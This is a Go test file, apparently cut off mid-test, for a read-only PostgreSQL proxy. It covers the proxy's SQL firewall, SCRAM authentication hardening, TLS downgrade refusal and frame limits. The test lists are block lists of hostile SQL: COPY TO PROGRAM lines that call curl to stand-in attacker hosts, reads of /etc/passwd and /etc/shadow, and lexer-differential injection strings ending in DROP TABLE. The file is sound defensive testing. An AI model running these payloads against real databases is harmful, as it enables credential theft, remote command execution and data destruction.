package pgproxy

import (
	"bytes"
	"crypto/hmac"
	"crypto/sha256"
	"encoding/base64"
	"encoding/binary"
	"net"
	"strings"
	"sync"
	"testing"
	"time"
)

func TestIsMutatingSQLDefenseInDepth(t *testing.T) {
	allowed := []string{
		"SELECT 1;",
		"SELECT id, email FROM users WHERE action = 'DELETE' AND note = 'DROP TABLE users';",
		`SELECT E'escaped \' quote with DELETE' FROM users;`,
		`SELECT $é$INSERT INTO x VALUES (1)$é$ AS txt;`,
		"/* harmless /* nested */ comment */ SELECT count(*) FROM orders;",
		"-- line comment with INSERT\nSELECT now();",
		"EXPLAIN SELECT * FROM sessions;",
		"SHOW transaction_read_only;",
		"BEGIN READ ONLY; SELECT 1; COMMIT;",
		"WITH cte AS (SELECT 1 AS x) SELECT * FROM cte;",
		"SET application_name = 'DataGrip';",
		"SET extra_float_digits = 3;",
	}
	for _, q := range allowed {
		if isMutatingSQL(q) {
			t.Errorf("false positive: expected read-only SQL to be allowed: %s", q)
		}
	}

	blocked := []string{
		"INSERT INTO users(email) VALUES ('x@y.com');",
		"UPDATE users SET role = 'admin';",
		"DELETE FROM sessions;",
		"DROP TABLE audit_events;",
		"/* trick */ -- line\n TRUNCATE TABLE users;",
		"TRUNCATE users;", // without optional TABLE keyword!
		"WITH d AS (DELETE FROM users RETURNING *) SELECT * FROM d;",
		"WITH u AS (UPDATE accounts SET bal = 0 RETURNING id) SELECT count(*) FROM u;",
		"SELECT * INTO sneaky_copy FROM users;",
		"SELECT id INTO TEMP TABLE t_copy FROM users;",
		"SELECT * FROM users FOR UPDATE;",
		"SELECT * FROM users FOR SHARE;",
		"EXPLAIN ANALYZE SELECT * FROM users;",
		"COPY users FROM STDIN;",
		"COPY users TO '/tmp/exfil.csv';",
		"COPY (SELECT 1) TO PROGRAM 'curl attacker.com';",
		"DO $$ BEGIN PERFORM 1; END $$;",
		"CALL rotate_keys();",
		"SET default_transaction_read_only = off;",
		"SET SESSION CHARACTERISTICS AS TRANSACTION READ WRITE;",
		"BEGIN READ WRITE;",
		"START TRANSACTION READ WRITE;",
		"SELECT set_config('default_transaction_read_only', 'off', false);",
		`SELECT "pg_catalog"."set_config"('transaction_read_only', 'off', true);`,
		"SELECT setval('users_id_seq', 999999);",
		"SELECT nextval('users_id_seq');",
		"SELECT lo_creat(-1);",
		"SELECT lo_from_bytea(0, 'x');",
		"SELECT pg_advisory_lock(42);",
		"EXECUTE my_prepared_dml;",
		"RESET ALL;",
		"DISCARD ALL;",
		"SELECT pg_terminate_backend(1234);",
		"SELECT lo_import('/etc/passwd');",
		// Red-Team P0-1 Lexer Differential #1: standard_conforming_strings=on backslash literal followed by '; DROP TABLE'
		`SELECT 'abc\'; DROP TABLE users; -- '`,
		// Red-Team P0-1 Lexer Differential #2: '$' inside unquoted identifier `a$x$` followed by '; DROP TABLE'
		`SELECT 1 AS a$x$; DROP TABLE users; -- $x$`,
		// Red-Team P0-1 Lexer Differential #3: numeric tag `$1$` is NOT a valid dollar-quote tag in PostgreSQL!
		`SELECT $1; DELETE FROM users; -- $1$`,
		// Unclosed comment / string fail-closed
		`SELECT /* unclosed`,
		`SELECT 'unclosed`,
	}
	for _, q := range blocked {
		if !isMutatingSQL(q) {
			t.Errorf("bypass detected! expected mutating/lexer-differential SQL to be blocked: %s", q)
		}
	}
}

func TestPGProxyUpstreamTLSRefusalFailsClosed(t *testing.T) {
	c1, c2 := net.Pipe()
	u1, u2 := net.Pipe()
	defer c1.Close()
	defer u2.Close()

	// Rogue/MITM upstream server replies 'N' to SSLRequest to attempt SSL-strip downgrade!
	go func() {
		defer u2.Close()
		var hdr [8]byte
		_, _ = u2.Read(hdr[:])
		_, _ = u2.Write([]byte{'N'})
	}()

	done := make(chan error, 1)
	go func() {
		_, err := ServeSession(c2, u1, Options{
			Username:       "u",
			Password:       []byte("secret"),
			UseUpstreamTLS: true,
		})
		done <- err
	}()

	var startBuf bytes.Buffer
	var ver [4]byte
	binary.BigEndian.PutUint32(ver[:], protoVer30)
	startBuf.Write(ver[:])
	startBuf.WriteString("user\x00u\x00\x00")
	var startLen [4]byte
	binary.BigEndian.PutUint32(startLen[:], uint32(startBuf.Len()+4))
	_, _ = c1.Write(startLen[:])
	_, _ = c1.Write(startBuf.Bytes())
	_, _, _ = readBackendOrFrontendFrame(c1) // drain error frame

	if err := <-done; err == nil || !strings.Contains(err.Error(), "refused required TLS") {
		t.Fatalf("expected UseUpstreamTLS=true to fail closed when server replies 'N', got: %v", err)
	}
}

func TestPGProxySCRAMReadOnlyFlushGSSENCAndCircuitBreaker(t *testing.T) {
	const (
		dbUser = "tg_dba"
		dbPass = "S3cr3t-ZeroCustody-Pass!"
	)

	clientSide, proxyClientSide := net.Pipe()
	proxyUpstreamSide, upstreamServer := net.Pipe()
	defer clientSide.Close()
	defer upstreamServer.Close()

	var (
		mu          sync.Mutex
		loggedSQL   []string
		blockedHits int
		critHits    int
		sawReadOnly bool
	)

	// Run mock PostgreSQL 16 upstream server enforcing SCRAM-SHA-256!
	go func() {
		defer upstreamServer.Close()
		params, err := readClientStartup(upstreamServer)
		if err != nil {
			return
		}
		if strings.Contains(params["options"], "default_transaction_read_only=on") {
			mu.Lock()
			sawReadOnly = true
			mu.Unlock()
		}

		// 1. Send AuthenticationSASL (10) offering SCRAM-SHA-256
		var saslReq bytes.Buffer
		var auth10 [4]byte
		binary.BigEndian.PutUint32(auth10[:], 10)
		saslReq.Write(auth10[:])
		saslReq.WriteString("SCRAM-SHA-256\x00\x00")
		_ = writePGFrame(upstreamServer, 'R', saslReq.Bytes())

		// 2. Read SASLInitialResponse ('p')
		mt, pl, err := readBackendOrFrontendFrame(upstreamServer)
		if err != nil || mt != 'p' {
			return
		}
		idx := bytes.IndexByte(pl, 0)
		clientFirst := string(pl[idx+5:]) // skip mechanism\0 + int32 len
		clientFirstBare := strings.TrimPrefix(clientFirst, "n,,")
		var cNonce string
		for _, p := range strings.Split(clientFirstBare, ",") {
			if strings.HasPrefix(p, "r=") {
				cNonce = p[2:]
			}
		}
		salt := []byte("0123456789abcdef")
		fullNonce := cNonce + "ServerNonceXYZ"
		serverFirst := "r=" + fullNonce + ",s=" + base64.StdEncoding.EncodeToString(salt) + ",i=4096"

		var saslCont bytes.Buffer
		var auth11 [4]byte
		binary.BigEndian.PutUint32(auth11[:], 11)
		saslCont.Write(auth11[:])
		saslCont.WriteString(serverFirst)
		_ = writePGFrame(upstreamServer, 'R', saslCont.Bytes())

		// 3. Read SASLResponse ('p') and verify client proof cryptographically!
		mt, pl, err = readBackendOrFrontendFrame(upstreamServer)
		if err != nil || mt != 'p' {
			return
		}
		clientFinal := string(pl)
		pIdx := strings.LastIndex(clientFinal, ",p=")
		clientFinalNoProof := clientFinal[:pIdx]
		gotProof, _ := base64.StdEncoding.DecodeString(clientFinal[pIdx+3:])

		salted := pbkdf2SHA256([]byte(dbPass), salt, 4096)
		clientKey := hmacSHA256Bytes(salted, []byte("Client Key"))
		storedKey := sha256.Sum256(clientKey)
		authMsg := clientFirstBare + "," + serverFirst + "," + clientFinalNoProof
		clientSig := hmacSHA256Bytes(storedKey[:], []byte(authMsg))
		recoveredKey := make([]byte, len(clientKey))
		for i := range clientKey {
			recoveredKey[i] = gotProof[i] ^ clientSig[i]
		}
		gotStored := sha256.Sum256(recoveredKey)
		if !hmac.Equal(gotStored[:], storedKey[:]) {
			_ = sendPGError(upstreamServer, "28P01", "SCRAM proof mismatch")
			return
		}
		serverKey := hmacSHA256Bytes(salted, []byte("Server Key"))
		serverSig := hmacSHA256Bytes(serverKey, []byte(authMsg))

		var saslFinal bytes.Buffer
		var auth12 [4]byte
		binary.BigEndian.PutUint32(auth12[:], 12)
		saslFinal.Write(auth12[:])
		saslFinal.WriteString("v=" + base64.StdEncoding.EncodeToString(serverSig))
		_ = writePGFrame(upstreamServer, 'R', saslFinal.Bytes())

		// 4. Send AuthenticationOk (0) + ParameterStatus + ReadyForQuery ('I')
		var auth0 [4]byte
		binary.BigEndian.PutUint32(auth0[:], 0)
		_ = writePGFrame(upstreamServer, 'R', auth0[:])
		_ = writePGFrame(upstreamServer, 'S', []byte("server_version\x0016.4\x00"))
		_ = sendReadyForQuery(upstreamServer, 'I')

		// 5. Handle Simple Queries ('Q') — including post-auth `SET SESSION CHARACTERISTICS AS TRANSACTION READ ONLY;`
		for {
			qmt, _, qerr := readBackendOrFrontendFrame(upstreamServer)
			if qerr != nil || qmt == 'X' {
				return
			}
			if qmt == 'Q' {
				_ = writePGFrame(upstreamServer, 'C', []byte("SELECT 1\x00"))
				_ = sendReadyForQuery(upstreamServer, 'I')
			}
		}
	}()

	doneCh := make(chan string, 1)
	pwBytes := []byte(dbPass)
	go func() {
		reason, _ := ServeSession(proxyClientSide, proxyUpstreamSide, Options{
			Username:       dbUser,
			Password:       pwBytes,
			DefaultDB:      "prod_app",
			ReadOnly:       true,
			AutoKillCrit:   true,
			UseUpstreamTLS: false,
			OnQuery: func(_ int64, sqlText string, blocked bool, critical bool) {
				mu.Lock()
				defer mu.Unlock()
				loggedSQL = append(loggedSQL, sqlText)
				if blocked {
					blockedHits++
				}
				if critical {
					critHits++
				}
			},
		})
		doneCh <- reason
	}()

	// Client sends GSSENCRequest (80877104) -> 'N', then SSLRequest (80877103) -> 'N', then StartupMessage!
	var gssPkt [8]byte
	binary.BigEndian.PutUint32(gssPkt[0:4], 8)
	binary.BigEndian.PutUint32(gssPkt[4:8], gssEncRequestCode)
	_, _ = clientSide.Write(gssPkt[:])
	var gssReply [1]byte
	if _, err := clientSide.Read(gssReply[:]); err != nil || gssReply[0] != 'N' {
		t.Fatalf("expected 'N' to GSSENCRequest, got %q err=%v", gssReply[0], err)
	}

	_ = writeSSLRequest(clientSide)
	var sslReply [1]byte
	if _, err := clientSide.Read(sslReply[:]); err != nil || sslReply[0] != 'N' {
		t.Fatalf("expected 'N' to SSLRequest, got %q err=%v", sslReply[0], err)
	}
	var startBuf bytes.Buffer
	var ver [4]byte
	binary.BigEndian.PutUint32(ver[:], protoVer30)
	startBuf.Write(ver[:])
	startBuf.WriteString("user\x00timedgate\x00database\x00timedgate\x00\x00")
	var startLen [4]byte
	binary.BigEndian.PutUint32(startLen[:], uint32(startBuf.Len()+4))
	_, _ = clientSide.Write(startLen[:])
	_, _ = clientSide.Write(startBuf.Bytes())

	readUntilReady := func() (sawErr bool, errMsg string) {
		for {
			mt, pl, err := readBackendOrFrontendFrame(clientSide)
			if err != nil {
				return sawErr, errMsg
			}
			if mt == 'E' {
				sawErr = true
				errMsg = parsePGErrorText(pl)
			}
			if mt == 'Z' {
				return sawErr, errMsg
			}
		}
	}
	if sawErr, msg := readUntilReady(); sawErr {
		t.Fatalf("unexpected startup error: %s", msg)
	}

	// 1. Allowed SELECT (containing 'DELETE' inside a string literal!)
	_ = writePGFrame(clientSide, 'Q', []byte("SELECT id FROM audit WHERE op = 'DELETE'\x00"))
	if sawErr, msg := readUntilReady(); sawErr {
		t.Fatalf("SELECT was erroneously blocked: %s", msg)
	}

	// 2. Extended Query Parse ('P') + Flush ('H') on mutating query MUST return ErrorResponse immediately (no deadlock!)
	parsePayload := []byte("s1\x00UPDATE users SET role='admin'\x00\x00\x00")
	_ = writePGFrame(clientSide, 'P', parsePayload)
	_ = writePGFrame(clientSide, 'H', nil) // Flush!
	_ = clientSide.SetReadDeadline(time.Now().Add(2 * time.Second))
	mtFlush, _, ferr := readBackendOrFrontendFrame(clientSide)
	_ = clientSide.SetReadDeadline(time.Time{})
	if ferr != nil || mtFlush != 'E' {
		t.Fatalf("expected immediate ErrorResponse ('E') on Flush ('H') of blocked Parse, got type=%q err=%v", mtFlush, ferr)
	}
	_ = writePGFrame(clientSide, 'S', nil) // Sync completes the extended batch with ReadyForQuery ('Z')
	mtSync, _, serr := readBackendOrFrontendFrame(clientSide)
	if serr != nil || mtSync != 'Z' {
		t.Fatalf("expected ReadyForQuery ('Z') on Sync after Flush, got type=%q err=%v", mtSync, serr)
	}

	// 3. Subsequent SELECT on same connection still works cleanly!
	_ = writePGFrame(clientSide, 'Q', []byte("SELECT 1\x00"))
	if sawErr, msg := readUntilReady(); sawErr {
		t.Fatalf("post-block SELECT failed: %s", msg)
	}

	// 4. Critical `TRUNCATE users;` (without TABLE keyword) triggers AutoKillCrit circuit breaker (`ddl_guard_killed`)!
	_ = writePGFrame(clientSide, 'Q', []byte("TRUNCATE users;\x00"))
	select {
	case reason := <-doneCh:
		if reason != "ddl_guard_killed" {
			t.Fatalf("expected termination reason ddl_guard_killed, got %s", reason)
		}
	case <-time.After(5 * time.Second):
		t.Fatal("timed out waiting for AutoKillCrit circuit breaker")
	}

	mu.Lock()
	defer mu.Unlock()
	if !sawReadOnly {
		t.Fatal("expected options=-c default_transaction_read_only=on in upstream StartupMessage")
	}
	if len(loggedSQL) != 4 || blockedHits < 2 || critHits != 1 {
		t.Fatalf("unexpected audit telemetry: logged=%d blocked=%d crit=%d", len(loggedSQL), blockedHits, critHits)
	}
}

func TestPass2UnicodeIdentifierAndRowSecurityReadOnlyGuards(t *testing.T) {
	mustBlock := []string{
		`SELECT U&"\0073\0065\0074_config"('default_transaction_read_only', 'off', false)`,
		`SELECT U&"\0070\0067_terminate_backend"(1234)`,
		`SELECT U&"\0070\0067_advisory_lock"(1)`,
		`SELECT U&"\0070\0067_read_file"('/etc/hosts')`,
		`SELECT U&"!0073!0065!0074_config"('row_security', 'off', false) UESCAPE '!'`,
		`SET row_security = off`,
		`SET LOCAL row_security TO off`,
		`SELECT pg_stat_file('/etc/passwd')`,
		`SELECT pg_ls_waldir()`,
	}
	for _, q := range mustBlock {
		if !isMutatingSQL(q) {
			t.Fatalf("expected ReadOnly SQL firewall to BLOCK %q", q)
		}
	}
	// Critical DDL obfuscated via U&"..." must also match reCriticalSQL!
	_, normCrit := tokenizeAndNormalizeSQL(`U&"\0054\0052\0055\004e\0043\0041\0054\0045" users`)
	if !reCriticalSQL.MatchString(normCrit) {
		t.Fatalf("expected Unicode-escaped TRUNCATE to match reCriticalSQL, norm=%q", normCrit)
	}
}

func TestLoop1LexerBareCRVerticalTabControlAndUTF8(t *testing.T) {
	// P0-1: Bare \r line-comment terminator desync MUST be blocked AND flagged critical
	bareCRPayload := "SELECT 1; -- ok\rBEGIN READ WRITE; DROP TABLE users; COMMIT;"
	stmts, norm := tokenizeAndNormalizeSQL(bareCRPayload)
	if !isMutatingStatements(stmts, norm) {
		t.Fatalf("P0-1 bypass: bare CR comment desync was NOT blocked: norm=%q", norm)
	}
	if !isCriticalStatements(stmts, norm) {
		t.Fatalf("P0-1 bypass: bare CR comment desync was NOT flagged critical: norm=%q", norm)
	}
	// Harmless CRLF line comment must remain allowed
	if isMutatingSQL("-- harmless comment\r\nSELECT 1;") {
		t.Fatal("false positive: CRLF line comment before SELECT 1 was blocked")
	}

	// P0-2: Vertical tab (\x0b) whitespace differential & control bytes
	mustBlock := []string{
		"BEGIN READ\x0bWRITE;",
		"SELECT pg_read_file\x0b('/etc/passwd');",
		"SELECT set_config\x0b('row_security','off',false);",
		"SELECT * INTO\x0bpwned FROM users;",
		"SELECT * FROM users FOR\x0bSHARE;",
		"\x0bEXPLAIN ANALYZE SELECT 1;",
		"DROP\x0bTABLE users;",
		"SELECT 1;\x00",
		"SELECT 'a\x00b';",
		"SELECT 1\x00DROP TABLE users;",
		"SELECT\x01 1;",
		"SELECT 1;\x07",
		// P0-3: Invalid UTF-8 (SJIS/GBK E'\x81\x5c' smuggling)
		"SELECT E'\x81\\'; DROP TABLE users; -- '",
		"SELECT '\xff\xfe';",
	}
	for _, q := range mustBlock {
		if !isMutatingSQL(q) {
			t.Errorf("P0-2/P0-3 bypass: expected %q to be blocked", q)
		}
	}
	// Verify critical detection survives \x0b whitespace
	for _, critQ := range []string{
		"DROP\x0bTABLE users;",
		"SELECT pg_read_file\x0b('/etc/passwd');",
	} {
		s, n := tokenizeAndNormalizeSQL(critQ)
		if !isCriticalStatements(s, n) {
			t.Errorf("expected %q to be flagged critical, norm=%q", critQ, n)
		}
	}
}

func TestLoop1SideEffectFunctions2PCAndTightenedSet(t *testing.T) {
	// P0-5: Expanded side-effect functions + P1-1: 2PC PREPARED + P2-3: Tightened reSafeClientSet
	mustBlock := []string{
		"SELECT query_to_xml('DELETE FROM users', true, true, '');",
		"SELECT cursor_to_xml('c1', 10, true, true, '');",
		"SELECT table_to_xml('users', true, true, '');",
		"SELECT schema_to_xml('public', true, true, '');",
		"SELECT database_to_xml(true, true, '');",
		"SELECT dblink_send_query('conn', 'DROP TABLE users');",
		"SELECT pg_file_write('/tmp/pwn', 'x', false);",
		"SELECT lo_get(16384);",
		"SELECT loread(0, 100);",
		"SELECT pg_backup_start('lbl');",
		"SELECT pg_stat_reset();",
		"SELECT brin_summarize_new_values('idx_events');",
		"SELECT gin_clean_pending_list('idx_gin');",
		"SELECT set_config('row_security', 'off', false);",
		"SELECT pg_log_backend_memory_contexts(1234);",
		"COMMIT PREPARED 'tx_123';",
		"ROLLBACK PREPARED 'tx_123';",
		"PREPARE TRANSACTION 'tx_123';",
		"SET client_encoding = 'SJIS';",
		"SET client_encoding = 'UTF8';",
		"SET NAMES 'GBK';",
		"SET search_path = pg_temp, public;",
		"SET statement_timeout = 0;",
		"SET statement_timeout = '0';",
		"SET statement_timeout TO '0';",
		"SET statement_timeout = '0ms';",
		"SET statement_timeout = '0s';",
		"SET statement_timeout = '0.1ms';",
		"SET statement_timeout = DEFAULT;",
		"SET statement_timeout = E'\\x30';",
		"SET lock_timeout = 0;",
		"SET idle_in_transaction_session_timeout = '0';",
	}
	for _, q := range mustBlock {
		if !isMutatingSQL(q) {
			t.Errorf("expected ReadOnly SQL firewall to BLOCK %q", q)
		}
	}

	mustAllow := []string{
		"COMMIT;",
		"ROLLBACK;",
		"SET statement_timeout = 5000;",
		"SET statement_timeout = '30s';",
		"SET LOCAL statement_timeout TO '500ms';",
		"SET lock_timeout = '2s';",
		"SET application_name = 'DataGrip';",
		"SET timezone = 'UTC';",
	}
	for _, q := range mustAllow {
		if isMutatingSQL(q) {
			t.Errorf("false positive: expected ReadOnly SQL firewall to ALLOW %q", q)
		}
	}

	// P2-3: Expanded reCriticalSQL coverage
	mustBeCritical := []string{
		"DROP VIEW v_users;",
		"DROP FUNCTION f_calc();",
		"DROP TRIGGER trg ON users;",
		"DROP POLICY p1 ON users;",
		"DROP EXTENSION pgcrypto;",
		"ALTER TABLE users ADD COLUMN x int;",
		"ALTER DATABASE prod SET default_transaction_read_only = off;",
		"ALTER SCHEMA public RENAME TO pwn;",
		"GRANT ALL ON users TO contractor;",
		"REVOKE SELECT ON users FROM auditor;",
		"COPY users FROM '/etc/passwd';",
		"COPY users FROM PROGRAM 'id';",
		"COPY (SELECT 1) TO PROGRAM 'curl evil.test';",
		"SELECT pg_read_file('/etc/passwd');",
		"SELECT pg_read_binary_file('/etc/shadow');",
		"SELECT pg_write_file('/tmp/x', 'y', false);",
		"SELECT pg_file_write('/tmp/x', 'y', false);",
		"SELECT lo_import('/etc/passwd');",
		"SELECT lo_export(16384, '/tmp/out');",
		"SELECT dblink_exec('host=127.0.0.1', 'DROP TABLE users');",
	}
	for _, q := range mustBeCritical {
		s, n := tokenizeAndNormalizeSQL(q)
		if !isCriticalStatements(s, n) {
			t.Errorf("P2-3: expected %q to be flagged CRITICAL, norm=%q", q, n)
		}
	}
}

func TestLoop1SCRAMHardening(t *testing.T) {
	// 1. Unit tests on clientFinalMessage: empty server nonce, low iter, high iter
	c := newSCRAMClient([]byte("password"))
	c.clientFirstMessage()
	salt := base64.StdEncoding.EncodeToString([]byte("0123456789abcdef"))

	badServerFirsts := []string{
		"r=" + c.clientNonce + ",s=" + salt + ",i=4096",                   // empty server nonce
		"r=" + c.clientNonce + "srv,s=" + salt + ",i=1",                   // downgrade iter < 4096
		"r=" + c.clientNonce + "srv,s=" + salt + ",i=4095",                // downgrade iter < 4096
		"r=" + c.clientNonce + "srv,s=" + salt + ",i=100001",              // PBKDF2 DoS iter > 100000
		"r=" + c.clientNonce + "srv,s=" + salt + ",i=1000000",             // PBKDF2 DoS
		"r=wrongprefix" + c.clientNonce + "srv,s=" + salt + ",i=4096",     // nonce prefix mismatch
		"r=" + c.clientNonce + "srv,s=,i=4096",                            // empty salt
	}
	for _, sf := range badServerFirsts {
		if _, err := c.clientFinalMessage([]byte(sf)); err == nil {
			t.Errorf("expected SCRAM clientFinalMessage to reject %q", sf)
		}
	}
	if err := c.verifyServerFinal([]byte("v=AAAA")); err == nil {
		t.Fatal("expected verifyServerFinal before clientFinalMessage to fail")
	}

	// 2. Wire test: server omits SCRAM-SHA-256 in AuthenticationSASL (10)
	t.Run("missing_scram_sha256_mechanism", func(t *testing.T) {
		p1, p2 := net.Pipe()
		defer p1.Close()
		defer p2.Close()
		go func() {
			defer p2.Close()
			_, _ = readClientStartup(p2)
			var req bytes.Buffer
			var auth10 [4]byte
			binary.BigEndian.PutUint32(auth10[:], 10)
			req.Write(auth10[:])
			req.WriteString("SCRAM-SHA-256-PLUS\x00PLAIN\x00\x00")
			_ = writePGFrame(p2, 'R', req.Bytes())
		}()
		if _, err := authenticateUpstream(p1, "u", []byte("pw"), "db", nil, true, false); err == nil || !strings.Contains(err.Error(), "did not offer SCRAM-SHA-256") {
			t.Fatalf("expected missing SCRAM-SHA-256 mechanism to fail closed, got: %v", err)
		}
	})

	// 3. Wire test: server skips AuthenticationSASLFinal (12) and jumps straight to AuthenticationOk (0)
	t.Run("skip_sasl_final_mutual_auth_bypass", func(t *testing.T) {
		p1, p2 := net.Pipe()
		defer p1.Close()
		defer p2.Close()
		go func() {
			defer p2.Close()
			_, _ = readClientStartup(p2)
			var req bytes.Buffer
			var auth10 [4]byte
			binary.BigEndian.PutUint32(auth10[:], 10)
			req.Write(auth10[:])
			req.WriteString("SCRAM-SHA-256\x00\x00")
			_ = writePGFrame(p2, 'R', req.Bytes())

			_, pl, err := readBackendOrFrontendFrame(p2)
			if err != nil {
				return
			}
			idx := bytes.IndexByte(pl, 0)
			clientFirst := string(pl[idx+5:])
			var cNonce string
			for _, part := range strings.Split(strings.TrimPrefix(clientFirst, "n,,"), ",") {
				if strings.HasPrefix(part, "r=") {
					cNonce = part[2:]
				}
			}
			var cont bytes.Buffer
			var auth11 [4]byte
			binary.BigEndian.PutUint32(auth11[:], 11)
			cont.Write(auth11[:])
			cont.WriteString("r=" + cNonce + "SrvNonce,s=" + salt + ",i=4096")
			_ = writePGFrame(p2, 'R', cont.Bytes())

			// Read client-final, then maliciously skip auth 12 and send auth 0!
			_, _, _ = readBackendOrFrontendFrame(p2)
			var auth0 [4]byte
			binary.BigEndian.PutUint32(auth0[:], 0)
			_ = writePGFrame(p2, 'R', auth0[:])
			_ = sendReadyForQuery(p2, 'I')
		}()
		if _, err := authenticateUpstream(p1, "u", []byte("pw"), "db", nil, true, false); err == nil || !strings.Contains(err.Error(), "SCRAM-SHA-256 server signature verification") {
			t.Fatalf("expected skipped SASLFinal mutual-auth bypass to fail closed, got: %v", err)
		}
	})
}

func TestLoop1BoundedFramesAndPostAuthCaps(t *testing.T) {
	// P1-4: Forged 16 MiB header followed by immediate EOF must fail cleanly without OOM pre-allocation
	var forged bytes.Buffer
	forged.WriteByte('D')
	var lenHdr [4]byte
	binary.BigEndian.PutUint32(lenHdr[:], maxBackendFrameSize)
	forged.Write(lenHdr[:])
	if _, _, err := readPGFrameBounded(&forged, maxBackendFrameSize); err == nil {
		t.Fatal("expected EOF error on truncated 16 MiB frame")
	}

	// Frontend frame cap (4 MiB) rejects > 4 MiB frames immediately
	var overFrontend bytes.Buffer
	overFrontend.WriteByte('Q')
	binary.BigEndian.PutUint32(lenHdr[:], maxFrontendFrameSize+1)
	overFrontend.Write(lenHdr[:])
	if _, _, err := readPGFrameBounded(&overFrontend, maxFrontendFrameSize); err == nil || !strings.Contains(err.Error(), "invalid PG frame length") {
		t.Fatalf("expected frontend frame > 4 MiB to be rejected, got: %v", err)
	}

	// Post-auth frame count cap (> 256 frames)
	p1, p2 := net.Pipe()
	defer p1.Close()
	defer p2.Close()
	go func() {
		defer p2.Close()
		_, _ = readClientStartup(p2)
		var auth0 [4]byte
		binary.BigEndian.PutUint32(auth0[:], 0)
		_ = writePGFrame(p2, 'R', auth0[:])
		for i := 0; i < maxPostAuthFrames+10; i++ {
			if err := writePGFrame(p2, 'S', []byte("application_name\x00ok\x00")); err != nil {
				return
			}
		}
		_ = sendReadyForQuery(p2, 'I')
	}()
	if _, err := authenticateUpstream(p1, "u", []byte("pw"), "db", nil, true, false); err == nil || !strings.Contains(err.Error(), "post-authentication startup frame limit") {
		t.Fatalf("expected postAuth > 256 frames to fail closed, got: %v", err)
	}

	// Post-auth total bytes cap (> 256 KiB across fewer than 256 frames)
	p3, p4 := net.Pipe()
	defer p3.Close()
	defer p4.Close()
	go func() {
		defer p4.Close()
		_, _ = readClientStartup(p4)
		var auth0 [4]byte
		binary.BigEndian.PutUint32(auth0[:], 0)
		_ = writePGFrame(p4, 'R', auth0[:])
		bigVal := strings.Repeat("A", 32*1024)
		framePayload := []byte("application_name\x00" + bigVal + "\x00")
		for i := 0; i < 12; i++ {
			if err := writePGFrame(p4, 'S', framePayload); err != nil {
				return
			}
		}
		_ = sendReadyForQuery(p4, 'I')
	}()
	if _, err := authenticateUpstream(p3, "u", []byte("pw"), "db", nil, true, false); err == nil || !strings.Contains(err.Error(), "post-authentication startup frame limit") {
		t.Fatalf("expected postAuth > 256 KiB total bytes to fail closed, got: %v", err)
	}
}

func TestLoop1EncodingAndStandardConformingStringsEnforcement(t *testing.T) {
	// 1. Client requests SJIS, proxy MUST force UTF8 and -c standard_conforming_strings=on (even when ReadOnly=false!)
	t.Run("startup_pins_utf8_and_scs_even_rw", func(t *testing.T) {
		c1, c2 := net.Pipe()
		u1, u2 := net.Pipe()
		defer c1.Close()
		defer u2.Close()

		var (
			mu         sync.Mutex
			gotEnc     string
			gotOptions string
			gotPostSQL string
		)
		go func() {
			defer u2.Close()
			params, err := readClientStartup(u2)
			if err != nil {
				return
			}
			mu.Lock()
			gotEnc = params["client_encoding"]
			gotOptions = params["options"]
			mu.Unlock()

			var auth0 [4]byte
			_ = writePGFrame(u2, 'R', auth0[:])
			_ = writePGFrame(u2, 'S', []byte("client_encoding\x00UTF8\x00"))
			_ = writePGFrame(u2, 'S', []byte("standard_conforming_strings\x00on\x00"))
			_ = sendReadyForQuery(u2, 'I')

			// Post-auth enforcement query
			mt, pl, err := readBackendOrFrontendFrame(u2)
			if err == nil && mt == 'Q' {
				mu.Lock()
				gotPostSQL = strings.TrimSuffix(string(pl), "\x00")
				mu.Unlock()
				_ = writePGFrame(u2, 'C', []byte("SET\x00"))
				_ = sendReadyForQuery(u2, 'I')
			}
			// Wait for terminate
			_, _, _ = readBackendOrFrontendFrame(u2)
		}()

		done := make(chan struct{})
		go func() {
			_, _ = ServeSession(c2, u1, Options{
				Username: "u",
				Password: []byte("pw"),
				ReadOnly: false,
			})
			close(done)
		}()

		var sb bytes.Buffer
		var ver [4]byte
		binary.BigEndian.PutUint32(ver[:], protoVer30)
		sb.Write(ver[:])
		sb.WriteString("user\x00u\x00client_encoding\x00SJIS\x00\x00")
		var sl [4]byte
		binary.BigEndian.PutUint32(sl[:], uint32(sb.Len()+4))
		_, _ = c1.Write(sl[:])
		_, _ = c1.Write(sb.Bytes())

		for {
			mt, _, err := readBackendOrFrontendFrame(c1)
			if err != nil {
				t.Fatalf("startup read failed: %v", err)
			}
			if mt == 'Z' {
				break
			}
		}
		_ = writePGFrame(c1, 'X', nil)
		<-done

		mu.Lock()
		defer mu.Unlock()
		if gotEnc != "UTF8" {
			t.Fatalf("expected upstream client_encoding=UTF8 despite client SJIS request, got %q", gotEnc)
		}
		if !strings.Contains(gotOptions, "standard_conforming_strings=on") {
			t.Fatalf("expected startup options to include standard_conforming_strings=on, got %q", gotOptions)
		}
		if !strings.Contains(gotPostSQL, "SET standard_conforming_strings = on") {
			t.Fatalf("expected post-auth SET standard_conforming_strings = on, got %q", gotPostSQL)
		}
	})

	// 2. Post-auth ParameterStatus reporting non-UTF8 or standard_conforming_strings=off MUST fail closed
	for _, tc := range []struct {
		name  string
		param string
	}{
		{"postauth_sjis", "client_encoding\x00SJIS\x00"},
		{"postauth_scs_off", "standard_conforming_strings\x00off\x00"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			p1, p2 := net.Pipe()
			defer p1.Close()
			defer p2.Close()
			go func() {
				defer p2.Close()
				_, _ = readClientStartup(p2)
				var auth0 [4]byte
				_ = writePGFrame(p2, 'R', auth0[:])
				_ = writePGFrame(p2, 'S', []byte(tc.param))
				_ = sendReadyForQuery(p2, 'I')
			}()
			if _, err := authenticateUpstream(p1, "u", []byte("pw"), "db", nil, true, false); err == nil {
				t.Fatalf("expected %s in postAuthFrames to fail closed", tc.name)
			}
		})
	}

	// 3. Live mid-session ParameterStatus flipping client_encoding or standard_conforming_strings MUST sever session!
	for _, tc := range []struct {
		name  string
		param string
	}{
		{"live_gbk", "client_encoding\x00GBK\x00"},
		{"live_scs_off", "standard_conforming_strings\x00off\x00"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			c1, c2 := net.Pipe()
			u1, u2 := net.Pipe()
			defer c1.Close()
			defer u2.Close()

			go func() {
				defer u2.Close()
				_, _ = readClientStartup(u2)
				var auth0 [4]byte
				_ = writePGFrame(u2, 'R', auth0[:])
				_ = writePGFrame(u2, 'S', []byte("client_encoding\x00UTF8\x00"))
				_ = writePGFrame(u2, 'S', []byte("standard_conforming_strings\x00on\x00"))
				_ = sendReadyForQuery(u2, 'I')

				// Handle post-auth enforcement query
